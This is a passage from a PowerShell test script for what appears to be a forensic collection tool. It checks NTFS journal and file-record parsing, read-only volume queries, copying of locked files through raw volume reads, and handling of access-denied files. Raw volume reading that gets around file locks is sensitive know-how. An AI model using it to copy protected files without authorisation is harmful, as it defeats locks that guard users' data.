  if ($r.start % 4096 -eq 0 -and $r.start -gt 0 -and $r.next - $r.start -le 10000 -and [BitConverter]::ToInt64($r.data, 24) -eq $r.start -and $r.reached -eq $r.next) { $true } else { "start $($r.start) of $($r.next)" }
}
Check 'v2.14 records overwritten during the read are said, and the rest is read' {
  [FakeVolume]::Overtake = 8192; $r = Get-Journal; [FakeVolume]::First = 0
  if ($r.overtaken -and $r.start -eq 8192 -and $r.complete -and [BitConverter]::ToInt64($r.data, 24) -eq 8192) { $true } else { "$($r.overtaken) $($r.start) $($r.code)" }
}
Check 'v2.14 a drive without a journal, and a budget that runs out' {
  [FakeVolume]::Off = 1179; $r = Get-Journal; [FakeVolume]::Off = 0; $s = Get-Journal 1GB -1
  $r.code -eq 1179 -and -not $r.complete -and -not $s.complete -and $s.bytes -eq 0
}
Check 'v2.14 folders are kept and files are only counted' {
  for ($i = 0; $i -lt 10; $i++) { [FakeVolume]::Files.Add([FakeVolume]::Record([uint64](40 + $i), 5, 0, 0, $(if ($i % 2) { 0x20 } else { 0x10 }), "n$i")) }
  $to = New-Object System.IO.MemoryStream; $r = Read-FolderNames ([FakeVolume]) $null $to ([System.Diagnostics.Stopwatch]::StartNew()) 1e9
  if ($r.folders -eq 5 -and $r.files -eq 5 -and $r.complete -and $to.Length -eq 5 * 64) { $true } else { "$($r.folders) $($r.files) $($to.Length)" }
}
Check 'v2.14 only reading queries are sent to the volume' {
  $text = "$($body.Extent.Text)"; $sent = @([regex]::Matches($text, '\[uint32\](0x0009[0-9A-Fa-f]{4})') | ForEach-Object { $_.Groups[1].Value.ToUpper() } | Sort-Object -Unique) -join ','
  if ($sent -eq '0X00090068,0X00090073,0X000900B3,0X000900BB,0X000900F4') { $true } else { $sent }
}
Check 'v2.14 the second set of times from a file record' {
  $b = New-Object byte[] 1024; ([byte[]](0x46, 0x49, 0x4C, 0x45)).CopyTo($b, 0); $b[0x14] = 0x38
  $t = { param($s) [BitConverter]::GetBytes([DateTime]::Parse($s).ToFileTimeUtc()) }
  $b[0x38] = 0x10; $b[0x3C] = 0x60; $b[0x4C] = 0x18; (& $t '2026-05-02T10:00:03.1234567Z').CopyTo($b, 0x38 + 0x18 + 16)
  $o = 0x98; foreach ($name in 2, 1) { $b[$o] = 0x30; $b[$o + 4] = 0x70; $b[$o + 20] = 0x18; (& $t "2026-05-0${name}T10:00:00.7654321Z").CopyTo($b, $o + 0x18 + 8); (& $t '2026-05-02T10:00:02Z').CopyTo($b, $o + 0x18 + 16); $b[$o + 0x18 + 65] = $name; $b[$o + 0x18 + 64] = 5; [System.Text.Encoding]::Unicode.GetBytes('a.exe').CopyTo($b, $o + 0x18 + 66); $o += 0x70 }
  ([byte[]](0xFF, 0xFF, 0xFF, 0xFF)).CopyTo($b, $o)
  $r = ConvertFrom-FileRecord $b 0 1024 'A.EXE'
  if ((ConvertFrom-FileRecord $b 0 1024 'other.exe').created) { return 'another name was taken for this one' }
  if ($r.created -eq '2026-05-01T10:00:00.7654321Z' -and $r.changed -eq '2026-05-02T10:00:03.1234567Z' -and $null -eq (ConvertFrom-FileRecord (New-Object byte[] 1024) 0 1024 'a.exe')) { $true } else { "$($r.created) $($r.changed)" }
}

if ($elevated) {
  Check 'v2.14 a rename on the real system drive is in its journal, with its folder' {
    $dir = Join-Path $env:SystemDrive ('\afa-t-' + [guid]::NewGuid().ToString('N').Substring(0, 8)); New-Item -ItemType Directory -Path $dir | Out-Null
    [System.IO.File]::WriteAllText((Join-Path $dir 'before.docx'), 'x'); [System.IO.File]::Move((Join-Path $dir 'before.docx'), (Join-Path $dir 'after.docx.k7'))
    $r = Read-DriveJournal $env:SystemDrive $dir 64MB ([System.Diagnostics.Stopwatch]::StartNew()) 120000
    $ok = $r.state -in 'read', 'partial' -and $r.folders_complete -and $r.folders -gt 1000
    if ($ok) {
      $text = [System.Text.Encoding]::Unicode; $seen = $text.GetString([System.IO.File]::ReadAllBytes((Join-Path $dir $r.file))); $names = $text.GetString([System.IO.File]::ReadAllBytes((Join-Path $dir $r.folders_file)))
      $ok = $seen.Contains('before.docx') -and $seen.Contains('after.docx.k7') -and $names.Contains((Split-Path -Leaf $dir))
    }
    Remove-Item -LiteralPath $dir -Recurse -Force
    Write-Host "   journal: $($r.state), $($r.detail); $($r.files_seen) files seen"
    if ($ok) { $true } else { "$($r.state) / $($r.detail)" }
  }
  Check 'v2.9 a locked file is copied from the volume, byte for byte' {
    $dir = Join-Path $env:SystemDrive ('\afa-t-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $src = Join-Path $dir 'locked.dat'
    $bytes = New-Object byte[] 3333333; (New-Object Random 7).NextBytes($bytes)
    [System.IO.File]::WriteAllBytes($src, $bytes)
    $want = (Get-FileHash -LiteralPath $src -Algorithm SHA256).Hash
    # flush the volume so the clusters hold what was just written
    Write-VolumeCache -DriveLetter $env:SystemDrive[0] -ErrorAction SilentlyContinue
    $hold = [System.IO.File]::Open($src, 'Open', 'ReadWrite', 'None')
    try { $c = Copy-SourceFile $src (Join-Path $dir 'copy.dat') } finally { $hold.Dispose() }
    $got = if (Test-Path (Join-Path $dir 'copy.dat')) { (Get-FileHash -LiteralPath (Join-Path $dir 'copy.dat') -Algorithm SHA256).Hash } else { 'no copy' }
    Remove-Item -LiteralPath $dir -Recurse -Force
    if ($c.state -eq 'read' -and $c.method -eq 'volume read' -and $got -eq $want) { $true } else { "$($c.state) / $($c.method) / $($c.detail) / same=$($got -eq $want)" }
  }
  Check 'v2.9 a refused file is recorded as denied and not read another way' {
    $dir = Join-Path $env:SystemDrive ('\afa-t-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $src = Join-Path $dir 'refused.dat'; [System.IO.File]::WriteAllBytes($src, [byte[]](1..100))
    & icacls.exe $src /deny '*S-1-1-0:(R)' | Out-Null
    $c = Copy-SourceFile $src (Join-Path $dir 'copy.dat')
    $made = Test-Path (Join-Path $dir 'copy.dat')
    & icacls.exe $src /remove:d '*S-1-1-0' | Out-Null
    Remove-Item -LiteralPath $dir -Recurse -Force
    if ($c.state -eq 'denied' -and $c.method -eq 'file read' -and -not $made) { $true } else { "$($c.state) / $($c.method) / made=$made" }
  }
} else { Write-Output 'ok (skipped: the locked-file checks need an elevated Windows session)' }

if ($script:failed) { exit 1 } else { exit 0 }
